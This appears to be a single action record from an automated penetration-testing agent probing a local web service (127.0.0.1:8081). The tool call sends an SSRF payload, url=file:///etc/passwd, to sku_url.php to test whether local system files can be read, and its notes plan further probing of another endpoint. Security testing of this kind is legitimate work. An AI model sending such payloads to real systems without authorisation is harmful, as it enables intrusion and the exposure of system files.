# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if SSRF can read local files via file://","directly_call_identifier":"ssrf_local_file_read","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=file:///etc/passwd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"content":"尝试通过 sku_url.php 访问本地敏感文件，确认 SSRF 能否读取本地文件","id":"test_local_file_ssrf","op":"doing"},{"content":"探测 /sku_process 接口需要的 POST 参数或文件上传参数","id":"probe_sku_process_params","op":"doing"}]}
```

